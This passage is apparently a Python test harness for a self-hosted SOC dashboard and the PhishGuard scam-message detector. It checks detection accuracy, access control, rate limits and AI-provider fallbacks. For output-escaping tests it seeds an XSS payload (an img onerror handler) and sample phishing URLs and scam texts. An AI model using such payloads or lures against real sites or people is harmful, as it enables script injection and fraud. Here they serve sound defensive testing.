                for t in ("browser_events", "browser_sites", "browser_blocklist", "browser_clients"):
                    m._bdb.execute(f"DELETE FROM {t}")
                m._bdb.commit()
        if self.has_pg:
            with m._lock:
                m.pg_scans.clear()
                for attr in ("_pg_rate", "_rate"):
                    if hasattr(m, attr):
                        getattr(m, attr).clear()
                if hasattr(m, "pg_counters"):
                    m.pg_counters.update({"scanned": 0, "flagged": 0})
            if hasattr(m, "_db"):
                with m._db_lock:
                    m._db.execute("DELETE FROM scans"); m._db.commit()
            if os.path.exists(self.data_path):
                os.remove(self.data_path)
            m.PG_STORE.__init__(self.data_path)
            if hasattr(m, "_ioc_cache"):
                m._ioc_cache["version"] = -1
        self.net.faults.clear()
        self.net.latency = 0.0

    def request(self, case: dict):
        headers = {"User-Agent": case.get("ua", CHROME)}
        if case.get("referrer"):
            headers["Referer"] = case["referrer"]
        kw = {"headers": headers, "environ_base": {"REMOTE_ADDR": case.get("ip", "192.0.2.88")}}
        if "json" in case:
            kw["json"] = case["json"]
        if "form" in case:
            kw["data"], kw["content_type"] = case["form"], "application/x-www-form-urlencoded"
        resp = self.client.open(case["path"], method=case.get("method", "GET"), **kw)
        return resp, self.mod.logs[-1]

    def scan(self, case: dict) -> dict:
        for attr in ("_pg_rate", "_rate"):  # harness sends many scans quickly; the limiter is tested separately
            if hasattr(self.mod, attr):
                getattr(self.mod, attr).clear()
        payload = {k: case.get(k, "") for k in ("mode", "sender", "subject", "body")}
        if case.get("headers"):
            payload["headers"] = case["headers"]
        r = self.client.post("/api/phishguard/scan", json=payload)
        data = r.get_json() or {}
        if r.status_code != 200:
            raise RuntimeError(f"scan API returned {r.status_code}: {data.get('error')}")
        return data

    def feedback(self, scan_id, verdict, ip="127.0.0.1"):
        return self.client.post("/api/phishguard/feedback", json={"scan_id": scan_id, "verdict": verdict},
                                environ_base={"REMOTE_ADDR": ip})

    # ── suites ──
    def suite_network(self, extra=(), only_extra=False, suite="network"):
        self.reset()
        sev_rank = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}
        tp = fp = tn = fn = 0
        for case in (list(extra) if only_extra else list(NETWORK_CASES) + list(extra)):
            if case.get("pg_only") and not self.has_ioc:
                continue
            self.mod.rate_windows.clear()  # keep cases independent
            resp, ev = self.request(case)
            flagged = sev_rank[ev["severity"]] >= 2
            ok = flagged if case["label"] == "malicious" else not flagged
            missing = [t for t in case.get("tags", []) if t not in ev["threat_tags"]]
            ok = ok and not missing and (resp.status_code == case.get("status", resp.status_code))
            tp += case["label"] == "malicious" and flagged; fn += case["label"] == "malicious" and not flagged
            fp += case["label"] == "benign" and flagged; tn += case["label"] == "benign" and not flagged
            exp = ("severity ≥ medium" if case["label"] == "malicious" else "severity ≤ low") + \
                  (f"; tags {', '.join(case['tags'])}" if case.get("tags") else "")
            act = f"{ev['severity']} ({ev['risk']}/100)" + (f"; tags {', '.join(ev['threat_tags'])}" if ev["threat_tags"] else "; no tags")
            self.record(suite, case["name"], ok, exp, act, {
                "request": f"{case.get('method', 'GET')} {case['path']}", "user_agent": case.get("ua", "browser"),
                "source": f"{ev['ip']} · {ev.get('city', '')}", "status": resp.status_code,
                "indicators": [f"{h['category']}: {h['keyword']} (in {h['source']})" for h in ev["keyword_hits"]],
                "missing_tags": missing})
        self.metrics[suite] = {"tp": tp, "fp": fp, "tn": tn, "fn": fn}

    def suite_security(self):
        self.reset()
        c, m = self.client, self.mod
        PUB = {"REMOTE_ADDR": "203.0.113.10"}
        if not self.has_soc:
            return self._security_pg_only()
        r = c.post("/api/block", json={"ip": "198.51.100.9"}, environ_base=PUB)
        self.record("security", "Outsider cannot block IPs", r.status_code in (401, 403), "403", str(r.status_code))
        r = c.post("/api/unblock", json={"ip": "198.51.100.9"}, environ_base=PUB)
        self.record("security", "Outsider cannot unblock IPs", r.status_code in (401, 403), "403", str(r.status_code))
        r = c.post("/api/demo", environ_base=PUB)
        self.record("security", "Outsider cannot start demo traffic", r.status_code in (401, 403), "403", str(r.status_code))
        r = c.post("/api/block", json={"ip": "not-an-ip"})
        self.record("security", "Invalid IP rejected", r.status_code == 400, "400", str(r.status_code))
        codes = [self.request({"path": "/log", "ip": "198.51.100.4"})[0].status_code for _ in range(34)]
        self.record("security", "Brute force auto-blocked after 30 requests/min", codes[28] == 200 and codes[30] == 403,
                    "200 until #30, then 403", f"#29={codes[28]}, #31={codes[30]}")
        n = len([a for a in m.alerts if a["ip"] == "198.51.100.4" and "Auto-blocked" in a["reason"]])
        self.record("security", "Exactly one auto-block alert (no spam)", n == 1, "1 alert", f"{n} alerts")
        c.post("/api/unblock", json={"ip": "198.51.100.4"})
        r, _ = self.request({"path": "/log", "ip": "198.51.100.4"})
        self.record("security", "Unblocked IP isn't re-blocked on its next request", r.status_code == 200, "200", str(r.status_code))
        big = c.post("/log", data="x" * (70 * 1024), content_type="text/plain")
        self.record("security", "Oversized request body rejected", big.status_code == 413, "413", str(big.status_code))
        fired, note = self.browser_xss_check()
        self.record("security", "Injected HTML never runs in the dashboard (headless browser)",
                    None if fired is None else fired == 0, "0 payloads executed",
                    note if fired is None else f"{fired} payloads executed", {"how": note})
        try:
            requests.get("https://example.com", timeout=3)
            leaked = True
        except Exception:
            leaked = False
        self.record("security", "Sandbox blocks outbound internet", not leaked, "blocked", "blocked" if not leaked else "LEAKED")
        if self.has_pg:
            r = self.feedback("pg-1", "scam", ip="203.0.113.10")
            self.record("security", "Outsider cannot train PhishGuard", r.status_code in (401, 403), "403", str(r.status_code))
            r = c.post("/api/phishguard/scan", json={"body": "x" * 6000})
            self.record("security", "Oversized message rejected", r.status_code == 413, "413", str(r.status_code))
            codes = [c.post("/api/phishguard/scan", json={"body": "hello"}, environ_base={"REMOTE_ADDR": "192.0.2.201"}).status_code for _ in range(32)]
            self.record("security", "Scan endpoint rate-limited at 30/min", codes.count(429) == 2, "2 × 429", f"{codes.count(429)} × 429")

    def _security_pg_only(self):
        c = self.client
        PUB = {"REMOTE_ADDR": "8.8.8.8"}
        r = c.get("/api/phishguard/scans", environ_base=PUB)
        self.record("security", "Internet visitors can't read your history", r.status_code == 401, "401", str(r.status_code))
        r = c.get("/api/phishguard/scans", environ_base={"REMOTE_ADDR": "192.168.1.20"})
        self.record("security", "Your phone on home Wi-Fi can", r.status_code == 200, "200", str(r.status_code))
        r = self.feedback("pg-1", "scam", ip="8.8.8.8")
        self.record("security", "Outsider cannot train PhishGuard", r.status_code in (401, 403), "401", str(r.status_code))
        r = c.post("/api/phishguard/scan", json={"body": "x" * 6000})
        self.record("security", "Oversized message rejected", r.status_code == 413, "413", str(r.status_code))
        codes = [c.post("/api/phishguard/scan", json={"body": "hello"}, environ_base={"REMOTE_ADDR": "192.168.1.21"}).status_code for _ in range(32)]
        self.record("security", "Check endpoint rate-limited at 30/min", codes.count(429) == 2, "2 × 429", f"{codes.count(429)} × 429")
        fired, note = self.browser_xss_check()
        self.record("security", "Injected HTML never runs in the app (headless browser)",
                    None if fired is None else fired == 0, "0 payloads executed",
                    note if fired is None else f"{fired} payloads executed", {"how": note})
        try:
            requests.get("https://example.com", timeout=3)
            leaked = True
        except Exception:
            leaked = False
        self.record("security", "Sandbox blocks outbound internet", not leaked, "blocked", "blocked" if not leaked else "LEAKED")

    def browser_xss_check(self):
        """Seed attacker-controlled text everywhere it can appear, render the real dashboard, see if any runs."""
        try:
            from playwright.sync_api import sync_playwright
        except ImportError:
            return None, "skipped: pip install playwright && playwright install chromium"
        from urllib.parse import quote
        from werkzeug.serving import make_server
        payload = '<img src=x onerror="window.__xss=(window.__xss||0)+1">'
        if self.has_soc:
            self.request({"path": "/wp-admin?x=" + quote(payload), "ip": "198.51.100.71", "ua": payload,
                          "referrer": "https://evil.example/" + quote(payload)})
            self.client.post("/api/block", json={"ip": "198.51.100.72", "reason": payload})
        if self.has_browser:
            self.client.post("/api/browser/events", headers={"X-SOC-Browser-Token": self.mod.BROWSER_TOKEN}, json={
                "client": {"id": "x", "name": payload}, "events": [{"url": "https://paypa1-login.top/verify-account?x=" + quote(payload), "type": "main_frame"}]})
            self.client.post("/api/browser/block", json={"site": "evil-site.top", "reason": payload})
        if self.has_pg:
            self.scan({"mode": "sms", "sender": payload, "body": payload + " verify now https://x-verify.top/login"})
        import logging
        logging.getLogger("werkzeug").setLevel(logging.ERROR)
        srv = make_server("127.0.0.1", 0, self.mod.app, threaded=True)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        surfaces = ["event log", "alerts", "blocklist", "top sources", "event drawer"]
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch()
                page = browser.new_page()
                page.goto(f"http://127.0.0.1:{srv.server_port}/")
                page.wait_for_timeout(3500 if self.has_soc else 1200)
                if page.locator("tr[data-id]").count():
                    page.locator("tr[data-id]").first.click(); page.wait_for_timeout(500); page.keyboard.press("Escape")
                if self.has_browser:
                    page.click("#tab-browser"); page.wait_for_timeout(1500)
                    if page.locator("[data-bwev]").count():
                        page.locator("[data-bwev]").first.click(); page.wait_for_timeout(500); page.keyboard.press("Escape")
                    surfaces += ["browser view", "browser blocklist", "browser event drawer"]
                if self.has_pg and not self.has_soc:
                    surfaces = ["history", "scan result", "training"]
                    page.click("[data-view=history]"); page.wait_for_timeout(600)
                    if page.locator("[data-scan]").count():
                        page.locator("[data-scan]").first.click(); page.wait_for_timeout(800)
                    # the Training tab is developer-only: switch developer mode on (allowed from this computer), then open it
                    page.evaluate("fetch('/api/dev/login', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: '{}'})")
                    page.wait_for_timeout(300)
                    page.goto(f"http://127.0.0.1:{srv.server_port}/#developer"); page.wait_for_timeout(1500)
                elif self.has_pg:
                    page.click("#tab-messages"); page.wait_for_timeout(1200)
                    if page.locator(".scan-row").count():
                        page.locator(".scan-row").first.click(); page.wait_for_timeout(800)
                    surfaces += ["recent scans", "scan result"]
                fired = page.evaluate("window.__xss || 0")
                browser.close()
        except Exception as exc:
            return None, f"skipped: browser unavailable ({str(exc).splitlines()[0][:120]})"
        finally:
            srv.shutdown()
        return fired, "checked " + ", ".join(surfaces)

    def message_cases(self, extra=()):
        builtin = {"harris-optin": "scam", "harris-pay": "scam", "bergen": "scam", "sandpiper": "scam",
                   "maple": "spam", "paypal": "scam", "dentist": "safe", "trailhead": "scam",
                   "link-paypal": "scam", "qr-upi": "scam", "es-otp": "scam", "ur-bisp": "scam", "hi-kyc": "scam", "roman-urdu-call": "scam", "de-mama": "scam", "imm-fee": "scam", "pay-train": "scam"}
        cases = [{"name": f"{e['title']} (built-in example)", "label": builtin.get(e["key"], "safe"), **e}
                 for e in self.mod.PG_EXAMPLES]
        return cases + list(MESSAGE_CASES) + list(extra)

    def suite_messages(self, extra=(), only_extra=False, suite="messages"):
        self.reset()
        self.set_ai(self.live_ai, self.live_ai)  # rules engine only unless real AI is in use
        stats = {"tp": 0, "fp": 0, "tn": 0, "fn": 0}
        for case in (list(extra) if only_extra else self.message_cases(extra)):
            r = self.scan(case)
            positive = case["label"] in ("scam", "spam")
            # a link or QR code gets the "Don't open" warning from 30 up, so that is the bar for links
            need = 55 if case["label"] == "scam" and case.get("mode") != "link" else 30
            ok = r["score"] >= need if positive else r["score"] < 30
            if case.get("expect_category"):
                ok = ok and r["category"] == case["expect_category"]
            flagged = r["score"] >= 30
            stats["tp" if positive and flagged else "fn" if positive else "fp" if flagged else "tn"] += 1
            exp = {"scam": "Likely scam (≥ 55)", "spam": "flagged (≥ 30)", "safe": "not flagged (< 30)"}[case["label"]]
            if case.get("mode") == "link" and case["label"] == "scam":
                exp = "\"Don't open\" warning (≥ 30)"
            self.record(suite, case["name"], ok, exp, f"{r['verdict']} ({r['score']}/100) · {r['category'] or 'no category'}", {
                "sender": case.get("sender", ""), "subject": case.get("subject", ""), "message": case.get("body", ""),
                "signals": [f"{f['points']:+d}  {f['text']}  [{f['module']}]" for f in r["flags"]],
                "ai": [f"{o['provider']}: {o.get('score', o.get('error'))}" for o in r.get("ai", [])]})
        self.metrics[suite + "_msgs" if suite == "custom" else suite] = stats
        self.set_ai(True, True)

    def suite_training(self):
        self.reset()
        self.set_ai(not self.live_ai or bool(self.ai_keys["claude"]), False)
        S = "training"
        self.client.post("/api/dev/login", json={})  # the training view is developer-only (no-op on builds without it)
        novel = {"mode": "sms", "sender": "+1 (302) 555-0199",
                 "body": "Your parcel is on hold. Pay the $1.99 redelivery fee at https://parcel-redeliver-hold.com/pay or call 302-555-0177"}
        r1 = self.scan(novel)
        self.record(S, "1 · Scan an unseen scam", True, "baseline score", f"{r1['verdict']} ({r1['score']}/100)",
                    {"signals": [f"{f['points']:+d}  {f['text']}" for f in r1["flags"]]})
        fb = self.feedback(r1["id"], "scam").get_json()
        learned = {(x["kind"], x["value"]) for x in fb.get("learned", [])}
        want = {("senders", "3025550199"), ("domains", "parcel-redeliver-hold.com"), ("phones", "3025550177")}
        self.record(S, "2 · Confirm it → indicators learned", want <= learned, "sender, domain, callback number",
                    ", ".join(f"{k[:-1]} {v}" for k, v in sorted(learned)) or "nothing")
        r2 = self.scan({"mode": "sms", "sender": "(302) 555-0199", "body": "Reminder about your delivery."})
        hit = any(f["module"] == "Your training" for f in r2["flags"])
        self.record(S, "3 · Same sender, harmless-looking text", hit and r2["score"] >= 30, "flagged by your training",
                    f"{r2['verdict']} ({r2['score']}/100)", {"signals": [f"{f['points']:+d}  {f['text']}" for f in r2["flags"]]})
        r3 = self.scan({"mode": "sms", "sender": "(410) 555-0123", "body": "Track it here: parcel-redeliver-hold.com/t/88"})
        self.record(S, "4 · New sender, learned domain", any("previously confirmed" in f["text"] for f in r3["flags"]),
                    "domain recognised", f"{r3['verdict']} ({r3['score']}/100)")
        if r3.get("ai") and not self.live_ai:
            reached = any("matches an example you confirmed" in (o.get("reasoning") or "") for o in r3["ai"])
            self.record(S, "5 · Confirmed example reaches the AI as context", reached, "AI cites your example",
                        "; ".join(o.get("reasoning", o.get("error", "")) for o in r3["ai"]))
        if self.has_soc:
            _, ev = self.request({"path": "/log?u=https%3A%2F%2Fparcel-redeliver-hold.com%2Fpay", "ip": "192.0.2.201"})
            self.record(S, "6 · Learned domain flagged in web traffic", "KNOWN_SCAM_IOC" in ev["threat_tags"],
                        "Known scam IOC on Network tab", f"{ev['severity']}; tags {', '.join(ev['threat_tags']) or 'none'}")
        else:
            feed = self.client.get("/api/iocs").get_json()
            self.record(S, "6 · Learned domain published for the SOC dashboard", "parcel-redeliver-hold.com" in feed["domains"],
                        "listed in /api/iocs", f"{len(feed['domains'])} domains in feed")
        fresh = self.mod.TrainingStore(self.data_path)
        self.record(S, "7 · Training survives a restart", "parcel-redeliver-hold.com" in fresh.data["iocs"]["domains"],
                    "domain still stored after reload", "stored" if "parcel-redeliver-hold.com" in fresh.data["iocs"]["domains"] else "lost")
        self.feedback(r1["id"], "safe")
        tr = self.client.get("/api/phishguard/training").get_json()
        gone = not any(i["value"] == "parcel-redeliver-hold.com" for i in tr["iocs"])
        self.record(S, "8 · Change verdict to safe → retracted", gone and any(i["value"] == "3025550199" for i in tr["allow"]),
                    "indicators removed, sender trusted", f"{len(tr['iocs'])} indicators left, {len(tr['allow'])} trusted senders")
        if self.has_soc:
            _, ev = self.request({"path": "/log?u=parcel-redeliver-hold.com", "ip": "192.0.2.201"})
            self.record(S, "9 · Retracted domain no longer flagged on network", "KNOWN_SCAM_IOC" not in ev["threat_tags"],
                        "no IOC tag", ", ".join(ev["threat_tags"]) or "no tags")
        else:
            feed = self.client.get("/api/iocs").get_json()
            self.record(S, "9 · Retracted domain removed from the SOC feed", "parcel-redeliver-hold.com" not in feed["domains"],
                        "not in /api/iocs", f"{len(feed['domains'])} domains in feed")
        r4 = self.scan({"mode": "sms", "sender": "(302) 555-0199", "body": "Reminder about your delivery."})
        self.record(S, "10 · Trusted sender gets −30", any(f["points"] == -30 for f in r4["flags"]), "−30 applied",
                    f"{r4['verdict']} ({r4['score']}/100)")
        self.set_ai(True, True)

    def suite_browser(self):
        self.reset()
        m, c, S = self.mod, self.client, "browser"
        tp = fp = tn = fn = 0
        for name, url, rtype, label in BROWSER_CASES:
            a = m.analyze_browser_url(url, rtype)
            flagged = a["risk"] >= 30
            ok = {"benign": a["risk"] < 30, "notice": 30 <= a["risk"] < 55, "malicious": flagged}[label]
            if label == "malicious":
                tp += flagged; fn += not flagged
            elif label == "benign":
                fp += flagged; tn += not flagged
            exp = {"benign": "not flagged (< 30)", "notice": "worth a look (30–54)", "malicious": "flagged (≥ 30)"}[label]
            self.record(S, name, ok, exp, f"{a['severity']} ({a['risk']}/100)", {"url": url, "type": rtype, "why": a["reasons"]})
        self.metrics["browser"] = {"tp": tp, "fp": fp, "tn": tn, "fn": fn}
        H = {"X-SOC-Browser-Token": m.BROWSER_TOKEN}
        ev = lambda url, t="main_frame": {"url": url, "type": t, "t": time.time() * 1000}
        r = c.post("/api/browser/events", json={"events": [ev("https://example.com/")]})
        self.record(S, "Extension without token is rejected", r.status_code == 401, "401", str(r.status_code))
        r = c.post("/api/browser/events", headers={"X-SOC-Browser-Token": "nope"}, json={"events": [ev("https://example.com/")]})
        self.record(S, "Extension with wrong token is rejected", r.status_code == 401, "401", str(r.status_code))
        r = c.post("/api/browser/events", headers=H, json={"events": [ev("https://example.com/")] * 1001})
        self.record(S, "Oversized batch rejected", r.status_code == 400, "400", str(r.status_code))
        batch = [ev("https://news.example.org/story?id=42&utm_source=mail"), ev("https://cdn.example.org/a.js", "script"),
                 ev("http://paypa1-secure-login.top/account-suspended/verify-account?session=abc"),
                 ev("http://localhost/api/stats", "xmlhttprequest"), ev("chrome-extension://abc/popup.html"),
                 {"url": "https://ads.tracker.example/px", "type": "image", "error": "net::ERR_BLOCKED_BY_CLIENT"}]
        r = c.post("/api/browser/events", headers=H, json={"client": {"id": "t1", "name": "Test Chrome"}, "events": batch})
        j = r.get_json() or {}
        self.record(S, "Batch accepted; dashboard's own and non-web URLs skipped", r.status_code == 200 and j.get("accepted") == 4 and j.get("skipped") == 2,
                    "4 accepted, 2 skipped", str(j))
        rows = c.get("/api/browser/events").get_json()
        story = next((x for x in rows if x["host"] == "news.example.org"), {})
        phish = next((x for x in rows if x["host"] == "paypa1-secure-login.top"), {})
        self.record(S, "Privacy: normal requests stored without query strings", story.get("url") == "https://news.example.org/story",
                    "https://news.example.org/story", story.get("url", "missing"))
        self.record(S, "Flagged requests keep the full URL for review", "session=abc" in phish.get("url", ""),
                    "full URL", phish.get("url", "missing"))
        sm = c.get("/api/browser/summary").get_json()
        self.record(S, "Daily summary counts requests, pages, new sites, blocks",
                    sm["requests"] == 4 and sm["pages"] == 2 and sm["new_sites"] == 3 and sm["blocked"] == 1 and sm["flagged"] >= 1,
                    "4 requests · 2 pages · 3 new sites (news + cdn are one site) · 1 blocked", f"{sm['requests']} · {sm['pages']} · {sm['new_sites']} · {sm['blocked']}")
        al = [a for a in getattr(m, "alerts", []) if a["category"] == "BROWSER"]
        self.record(S, "High-risk browsing raises a dashboard alert", len(al) >= 1, "≥ 1 alert", f"{len(al)} alert(s)")
        PUB = {"REMOTE_ADDR": "8.8.8.8"}
        r = c.get("/api/browser/summary", environ_base=PUB)
        self.record(S, "Outsiders can't read your browsing summary", r.status_code in (401, 403), "403", str(r.status_code))
        r = c.post("/api/browser/block", json={"site": "evil.example"}, environ_base=PUB)
        self.record(S, "Outsiders can't change your browser blocklist", r.status_code in (401, 403), "403", str(r.status_code))
        r = c.post("/api/browser/block", json={"site": "https://www.evil-download.top/path"})
        self.record(S, "Block from dashboard (URL normalised to site)", r.status_code == 200 and r.get_json()["site"] == "evil-download.top",
                    "evil-download.top", str(r.get_json()))
        r = c.post("/api/browser/block", json={"site": "not a site"})
        self.record(S, "Invalid site rejected", r.status_code == 400, "400", str(r.status_code))
        r = c.get("/api/browser/blocklist", headers=H, environ_base=PUB)
        bl = r.get_json() if r.status_code == 200 else []
        self.record(S, "Extension (with token) can fetch the blocklist", r.status_code == 200 and bool(bl) and bl[0]["site"] == "evil-download.top",
                    "1 site", str(r.get_json())[:80])
        with m._bdb_lock:
            m._bdb.execute("INSERT INTO browser_events (ts, day, hour, site, host, url, risk, severity, tags, hits, reasons, blocked) "
                           "VALUES (?, '2020-01-01', 0, 'old.example', 'old.example', 'https://old.example/', 0, 'info', '[]', '[]', '[]', 0)",
                           (time.time() - (m.BROWSER_RETENTION_DAYS + 1) * 86400,))
            m._bdb.commit()
        n = m.purge_browser_history()
        self.record(S, f"History older than {m.BROWSER_RETENTION_DAYS} days is deleted", n == 1, "1 old row removed", f"{n} removed")

    def suite_ai(self):
        if self.live_ai:
            self.reset()
            for prov in ("claude", "gemini"):
                if not self.ai_keys[prov]:
                    continue
                self.set_ai(prov == "claude", prov == "gemini")
                r = self.scan(self.mod.PG_EXAMPLES[1])
                o = (r.get("ai") or [{}])[0]
                self.record("ai", f"Live {prov.title()} call", "score" in o, "valid opinion", str(o.get("score", o.get("error"))),
                            {"reasoning": o.get("reasoning", ""), "model": o.get("model", "")})
            self.set_ai(True, True)
            return
        S = "ai"
        msg = {"mode": "sms", "sender": "(555) 010-2000", "body": "Pay your toll balance today: https://ez-toll-pay.xyz"}
        combos = [("No keys configured", False, False), ("Claude only", True, False), ("Gemini only", False, True), ("Claude + Gemini", True, True)]
        for label, cl, ge in combos:
            self.reset(); self.set_ai(cl, ge)
            r = self.scan(msg)
            provs = sorted(o["provider"] for o in r["ai"])
            want = sorted(p for p, on in (("Claude", cl), ("Gemini", ge)) if on)
            avg = round(sum(o["score"] for o in r["ai"]) / len(r["ai"])) if r["ai"] else None
            blended = r["score"] == (r["heuristic_score"] if avg is None else round((r["heuristic_score"] + avg) / 2))
            self.record(S, label, provs == want and blended, f"opinions from {', '.join(want) or 'none'}; score blended",
                        f"rules {r['heuristic_score']} + AI {avg} → {r['score']}",
                        {"opinions": [f"{o['provider']} ({o['model']}): {o.get('score')} — {o.get('reasoning', '')}" for o in r["ai"]]})
        self.reset(); self.set_ai(False, True)
        self.scan(msg)
        call = next(c for c in self.net.calls[::-1] if "generativelanguage" in c["url"])
        ok = SIM_KEY not in call["url"] and call["headers"].get("x-goog-api-key") == SIM_KEY
        self.record(S, "Gemini key sent in header, never in URL", ok, "header only", "header only" if ok else "KEY IN URL")
        faults = [("Gemini safety block", "Gemini", "safety", "safety"), ("Gemini model not found", "Gemini", "404", "not found"),
                  ("Gemini empty reply", "Gemini", "empty", "MAX_TOKENS"), ("Claude bad API key", "Claude", "auth", "invalid"),
                  ("Claude reply without JSON", "Claude", "garbage", "no JSON"), ("Claude rate limited", "Claude", "rate", "Rate limit")]
        for label, prov, fault, needle in faults:
            self.reset(); self.set_ai(True, True); self.net.faults[prov] = fault
            r = self.scan(msg)
            bad = next(o for o in r["ai"] if o["provider"] == prov)
            other = next(o for o in r["ai"] if o["provider"] != prov)
            ok = needle.lower() in bad.get("error", "").lower() and r["ai_score"] == other.get("score")
            self.record(S, f"{label} → other provider still used", ok, f"error shown; score from {other['provider']}",
                        f"{prov}: {bad.get('error', bad.get('score'))}")
        self.reset(); self.set_ai(True, True); self.net.faults.update({"Claude": "timeout", "Gemini": "timeout"})
        r = self.scan(msg)
        self.record(S, "Both providers time out → rules engine only", r["score"] == r["heuristic_score"] and r["ai_score"] is None,
                    "score = rules score", f"rules {r['heuristic_score']} → {r['score']}")
        self.reset(); self.set_ai(True, True); self.net.latency = 0.4
        t0 = time.perf_counter(); self.scan(msg); dt = time.perf_counter() - t0
        self.record(S, "Providers queried in parallel", dt < 0.7, "≈ 0.4 s (not 0.8 s)", f"{dt:.2f} s")
        self.set_ai(True, True)

    def run(self, suites, extra):
        order = ["network", "security", "browser", "messages", "training", "ai", "custom"]
        for name in order:
            if name not in suites:
                continue
            if name in ("messages", "training", "ai") and not self.has_pg:
                continue
            if name == "network" and not self.has_soc:
                continue
            if name == "browser" and not self.has_browser:
                continue
            t0 = time.perf_counter()
            if name == "custom":
                if extra.get("network") and self.has_soc:
                    self.suite_network(extra["network"], only_extra=True, suite="custom")
                if extra.get("messages") and self.has_pg:
                    self.suite_messages(extra["messages"], only_extra=True, suite="custom")
            else:
                getattr(self, f"suite_{name}")()
            rows = [r for r in self.results if r["suite"] == name]
            skipped = sum(r["passed"] is None for r in rows)
            print(f"  {name:9} {sum(r['passed'] is True for r in rows):3}/{len(rows) - skipped:<3} passed"
                  f"{f', {skipped} skipped' if skipped else ''}  ({time.perf_counter() - t0:.1f}s)")

    def cleanup(self):
        shutil.rmtree(self.tmp, ignore_errors=True)


# ══════════════════════════════════════════════════════════════════════════════
# REPORT
# ══════════════════════════════════════════════════════════════════════════════
SUITE_INFO = {
    "network": ("Network detection", "Labelled web requests. Attacks should reach medium severity or higher; normal traffic should stay low."),
    "security": ("Security controls", "Access control, rate limiting, input limits, output escaping, and the sandbox's own network block."),
    "messages": ("Message detection", "Labelled SMS and email. Scams should score 55 or more, unwanted spam 30 or more, and genuine messages under 30."),
    "training": ("Training loop", "One message followed through confirm, reuse, restart, and retraction, in order."),
    "browser": ("Browser monitoring", "Labelled URLs your browser might request (legitimate ones include security news, sign-in pages and an installer download), plus the extension's ingest, privacy and blocklist endpoints."),
    "ai": ("AI providers", "Claude and Gemini configurations and failure modes, using simulated models that speak each real API format."),
    "custom": ("Your scenarios", "Cases loaded from your scenarios file."),
}


APP_NAMES = {"soc_dashboard.py": "SOC dashboard", "phishguard.py": "PhishGuard", "phishguard_soc.py": "PhishGuard SOC",
             "soc_dashboard_v3.py": "SOC dashboard v3"}
METRIC_TITLES = {"network": "Server traffic: requests", "browser": "Browser: URLs", "messages": "Messages: rules engine"}


def _suite_title(key: str) -> str:
    target, _, suite = key.rpartition(":")
    return (APP_NAMES.get(target, target) + " · " if target else "") + SUITE_INFO[suite][0]


def _cls(r):
    return "skip" if r["passed"] is None else "ok" if r["passed"] else "bad"


def _metric_block(title, m):
    if not m:
        return ""
    pos, neg = m["tp"] + m["fn"], m["tn"] + m["fp"]
    det = f"{m['tp']} of {pos}" if pos else "—"
    fa = f"{m['fp']} of {neg}" if neg else "—"
    prec = f"{100 * m['tp'] / (m['tp'] + m['fp']):.0f}%" if m["tp"] + m["fp"] else "—"
    return f"""<div class="metric"><h3>{html.escape(title)}</h3>
      <dl><dt>Threats caught</dt><dd>{det}</dd><dt>False alarms</dt><dd>{fa}</dd><dt>Precision</dt><dd>{prec}</dd></dl></div>"""


def write_report(bench: Bench, path_html: str, path_json: str, duration: float):
    res = bench.results
    passed = sum(r["passed"] is True for r in res)
    skipped = sum(r["passed"] is None for r in res)
    when = datetime.now().strftime("%B %-d, %Y at %H:%M") if os.name != "nt" else datetime.now().strftime("%B %d, %Y at %H:%M")
    ai_mode = "your real Claude/Gemini keys" if bench.live_ai else "simulated Claude and Gemini models"
    suites = list(dict.fromkeys(r["suite"] for r in res))
    rack = "".join(
        f'<div class="rack-row"><span class="rack-l">{html.escape(_suite_title(s))}</span><span class="rack-c">'
        + "".join(f'<a href="#c{i}" class="cell {_cls(r)}" title="{html.escape(r["name"])}"></a>'
                  for i, r in enumerate(res) if r["suite"] == s)
        + "</span></div>" for s in suites)
    sections = []
    for s in suites:
        rows = []
        for i, r in enumerate(res):
            if r["suite"] != s:
                continue
            det = ""
            if r["detail"]:
                items = []
                for k, v in r["detail"].items():
                    if v in ("", [], None):
                        continue
                    val = "<br>".join(html.escape(str(x)) for x in v) if isinstance(v, list) else html.escape(str(v))
                    items.append(f"<dt>{html.escape(k.replace('_', ' ').capitalize())}</dt><dd>{val}</dd>")
                det = f'<details><summary>Details</summary><dl class="kv">{"".join(items)}</dl></details>' if items else ""
            rows.append(f"""<tr id="c{i}" class="{_cls(r)}">
              <td class="st">{ {'ok': 'Pass', 'bad': 'Fail', 'skip': 'Skipped'}[_cls(r)] }</td>
              <td><div class="nm">{html.escape(r['name'])}</div>{det}</td>
              <td>{html.escape(str(r['expected']))}</td><td>{html.escape(str(r['actual']))}</td></tr>""")
        n_ok = sum(r["passed"] is True for r in res if r["suite"] == s)
        n = sum(r["suite"] == s and r["passed"] is not None for r in res)
        sections.append(f"""<section><h2>{html.escape(_suite_title(s))} <span class="cnt">{n_ok} of {n} passed</span></h2>
          <p class="lede">{html.escape(SUITE_INFO[s.rpartition(":")[2]][1])}</p>
          <div class="tw"><table><thead><tr><th>Result</th><th>Check</th><th>Expected</th><th>Got</th></tr></thead>
          <tbody>{''.join(rows)}</tbody></table></div></section>""")
    failures = [r for r in res if r["passed"] is False]
    headline = ("" if not failures else
                f"{len(failures)} check{'s' if len(failures) != 1 else ''} failed — listed in red below.")
    page = f"""<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover"><title>Sandbox run · {html.escape(bench.target)}</title>
<style>
:root{{--paper:#f6f7f9;--card:#fff;--ink:#15233f;--sub:#56627a;--rule:#d8dde6;--ok:#17784a;--bad:#bf3a30;--warn:#a86a12;
  --th:#fafbfc;--bad-row:#fdf3f2;--skip:#b9c0cc;--target:rgba(21,35,63,.05);color-scheme:light}}
@media (prefers-color-scheme:dark){{:root:not([data-theme="light"]){{--paper:#10151f;--card:#161d2b;--ink:#e6ebf3;--sub:#9aa6ba;--rule:#2a3346;
  --ok:#3ecf8e;--bad:#ff7a6e;--warn:#e0a43a;--th:#1b2334;--bad-row:rgba(255,122,110,.08);--skip:#4b5568;--target:rgba(230,235,243,.06);color-scheme:dark}}}}
:root[data-theme="dark"]{{--paper:#10151f;--card:#161d2b;--ink:#e6ebf3;--sub:#9aa6ba;--rule:#2a3346;
